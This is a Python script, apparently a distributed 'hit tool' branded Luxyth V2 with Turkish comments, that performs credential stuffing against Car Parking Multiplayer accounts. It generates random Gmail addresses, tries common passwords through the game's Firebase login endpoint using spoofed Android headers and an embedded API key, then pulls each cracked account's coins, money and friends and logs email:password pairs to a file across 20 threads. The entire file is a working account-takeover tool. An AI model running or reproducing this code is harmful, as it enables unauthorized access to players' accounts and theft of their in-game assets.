import requests
import random
import datetime
import os
import colorama
from colorama import Fore, Style, init
import time
import json
from names import get_first_name
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed
import sys
  
init(autoreset=True)

# ────────────────────────────────────────────────
#          LİSANS KONTROLÜ (TIMESTAMP)
#  Örnek: 15 Şubat 2026 saat 23:59 (+04 için yaklaşık değer)
#  Kendi tarihin için epochconverter.com'dan unix timestamp al
DEAD_TIMESTAMP = 1769812202   # ← BURAYI DEĞİŞTİR (örnek: 15 Şubat 2026 23:59 +04)
# ────────────────────────────────────────────────

if int(time.time()) > DEAD_TIMESTAMP:
    print("\n" + "═"*70)
    print("      BU SÜRÜMÜN LİSANSI BİTMİŞTİR !")
    print("   Yeni sürüm için iletişime geç → @luxyth veya dm")
    print("═"*70)
    sys.exit(0)

ascii_art = r"""
  _     _    ___   ____     _________ _    _ 
 | |   | |  | \ \ / /\ \   / /__   __| |  | |
 | |   | |  | |\ V /  \ \_/ /   | |  | |__| |
 | |   | |  | | > <    \   /    | |  |  __  |
 | |___| |__| |/ . \    | |     | |  | |  | |
 |______\____//_/ \_\   |_|     |_|  |_|  |_|
"""
text = "Luxyth?𝐈𝐍𝐆 𝐇𝐈𝐓 𝐓𝐎𝐎𝐋"

# ANSI renk animasyonu
for char in ascii_art:
    print(Fore.GREEN + Style.BRIGHT + char + Style.RESET_ALL, end='', flush=True)
    time.sleep(0.01)
print(Fore.GREEN + Style.BRIGHT + "               " + "_"*27)
print(Fore.GREEN + Style.BRIGHT + "               " + text + "\n               " + "_"*27 + Style.RESET_ALL)
print(Fore.RED + Style.BRIGHT + "\n📁 TELEGRAM YOK → DOSYAYA YAZIYOR!\n")
print(Fore.RED + Style.BRIGHT + "---------------LUXYTH V2---------------")

# HITS DOSYASI
timestamp = datetime.datetime.now().strftime("%Y%m%d_%H%M")
HITS_FILE = f"cpm_hits_{timestamp}.txt"
print(f"💾 HITS: {os.path.abspath(HITS_FILE)}")

headers = {
    "Content-Type": "application/json",
    "X-Android-Package": "com.olzhas.carparking.multyplayer",
    "X-Android-Cert": "D4962F8124C2E09A66B97C8E326AFF805489FE39",
    "Accept-Language": "tr-TR, en-US",
    "X-Client-Version": "Android/Fallback/X22001001/FirebaseCore-Android",
    "X-Firebase-GMPID": "1:581727203278:android:af6b7dee042c8df539459f",
    "X-Firebase-Client": "H4sIAAAAAAAAAKtWykhNLCpJSk0sKVayio7VUSpLLSrOzM9TslIyUqoFAFyivEQfAAAA",
    "User-Agent": "Dalvik/2.1.0 (Linux; U; Android 9; A5010 Build/PI)",
    "Host": "www.googleapis.com",
    "Connection": "Keep-Alive",
    "Accept-Encoding": "gzip"
}

def decode_nested_json(d):
    for key, value in d.items():
        if isinstance(value, str):
            try:
                nested_value = json.loads(value)
                d[key] = decode_nested_json(nested_value)
            except json.JSONDecodeError:
                continue
        elif isinstance(value, dict):
            d[key] = decode_nested_json(value)
    return d

def save_hit(email, password, player_data):
    with open(HITS_FILE, "a", encoding="utf-8") as f:
        f.write(f"""
🚘 CPM HIT → {datetime.datetime.now().strftime('%d/%m/%Y %H:%M:%S')}
📧 EMAIL: {email}:{password}
👤 NAME: {player_data.get('Name', 'None')}
🪙 COINS: {player_data.get('coin', 'None')}
💰 MONEY: {player_data.get('money', 'None')}
👥 FRIENDS: {len(player_data.get('FriendsID', []))}
{'-'*50}\n""")

hit_count = 0
bad_count = 0
good_count = 0
lock = threading.Lock()

def carparking_login_and_info(email, password):
    global hit_count
    try:
        data = {
            "email": email,
            "password": password,
            "returnSecureToken": True,
            "clientType": "CLIENT_TYPE_ANDROID"
        }
        res = requests.post(
            "https://www.googleapis.com/identitytoolkit/v3/relyingparty/verifyPassword?key=AIzaSyBW1ZbMiUeDZHYUO2bY8Bfnf5rRgrQGPTM",
            json=data,
            headers=headers,
            timeout=8
        ).json()

        if "idToken" in res:
            tkn = res["idToken"]
            data2 = {"idToken": tkn}
            res2 = requests.post(
                "https://www.googleapis.com/identitytoolkit/v3/relyingparty/getAccountInfo?key=AIzaSyBW1ZbMiUeDZHYUO2bY8Bfnf5rRgrQGPTM",
                json=data2,
                headers=headers,
                timeout=8
            ).json()

            deta = res2['users'][0]['createdAt']
            data3 = {"data": "2893216D41959108CB8FA08951CB319B7AD80D02"}
            he = {
                "authorization": f"Bearer {tkn}",
                "firebase-instance-id-token": "f0Rstd-MTbydQx9M2eLlTM:APA91bF7UdxnXLAaybpBODKCRnyLu44eFWygoIfnLn7kOE9aujlb5WcvTv-EyA5mTNbVBPQ-r-x967XJqEA3TX23gGyXCSbMEEa2PIccvNU98uEcdun1qMgYbCOY4hPBBD2w6G9mfX_m",
                "content-type": "application/json; charset=utf-8",
                "accept-encoding": "gzip",
                "user-agent": "okhttp/3.12.13"
            }

            info = requests.post(
                "https://us-central1-cp-multiplayer.cloudfunctions.net/GetPlayerRecords2",
                json=data3,
                headers=he,
                timeout=8
            ).text

            data_account = json.loads(info)
            if 'result' in data_account:
                data_account['result'] = decode_nested_json(json.loads(data_account['result']))

            result_account = data_account["result"]
            Player_name = result_account.get('Name', 'None')
            Coins = result_account.get('coin', 'None')
            Money = result_account.get('money', 'None')

            player_data = {
                'Name': Player_name,
                'coin': Coins,
                'money': Money,
                'FriendsID': result_account.get('FriendsID', [])
            }
            save_hit(email, password, player_data)

            with lock:
                hit_count += 1
                print(f"\n{Fore.GREEN + Style.BRIGHT}🎉 HIT #{hit_count}!")
                print(f"📧 {email}:{password}")
                print(f"💰 Para: {Money} | 🪙 Coin: {Coins}")
                print("="*50 + Style.RESET_ALL)

            return True
        return False
    except:
        return False

def carparking_check(email):
    password_list = [
        "123456", "123456789", "12345678", "1234567", "123123",
        "111111", "123321", "654321", "000000", "password",
        "qwerty", "abc123", "Password123"
    ]
    for password in password_list:
        if carparking_login_and_info(email, password):
            return True
    return False

def worker():
    global bad_count, good_count
    while True:
        try:
            email_prefix = f"{get_first_name()}{''.join(random.choices('1234567890', k=random.randint(1,3)))}"
            email = f"{email_prefix}@gmail.com"

            if carparking_check(email):
                with lock:
                    good_count += 1
            else:
                with lock:
                    bad_count += 1

            with lock:
                os.system('cls' if os.name == 'nt' else 'clear')
                print(Fore.GREEN + Style.BRIGHT + ascii_art)
                print(f"\n{Fore.GREEN}💾 HITS: {os.path.abspath(HITS_FILE)}")
                print(f"\n{Fore.GREEN + Style.BRIGHT}[✔] HIT: {hit_count}   " +
                      f"{Fore.RED + Style.BRIGHT}[✖] BAD: {bad_count}   " +
                      f"{Fore.YELLOW + Style.BRIGHT}[+] GOOD: {good_count}")
                print(f"{Fore.CYAN}⏱️ Süre: {datetime.datetime.now().strftime('%H:%M:%S')}")
        except:
            pass

if __name__ == "__main__":
    print(f"\n🚀 {Fore.GREEN + Style.BRIGHT}20 THREAD BAŞLIYOR... CTRL+C ile dur!\n")
    num_threads = 20
    with ThreadPoolExecutor(max_workers=num_threads) as executor:
        futures = [executor.submit(worker) for _ in range(num_threads)]
        try:
            while True:
                time.sleep(0.5)
        except KeyboardInterrupt:
            print(f"\n\n{Fore.YELLOW}🛑 Durduruldu! HITS: {hit_count}")
            print(f"📁 {HITS_FILE} kontrol et!")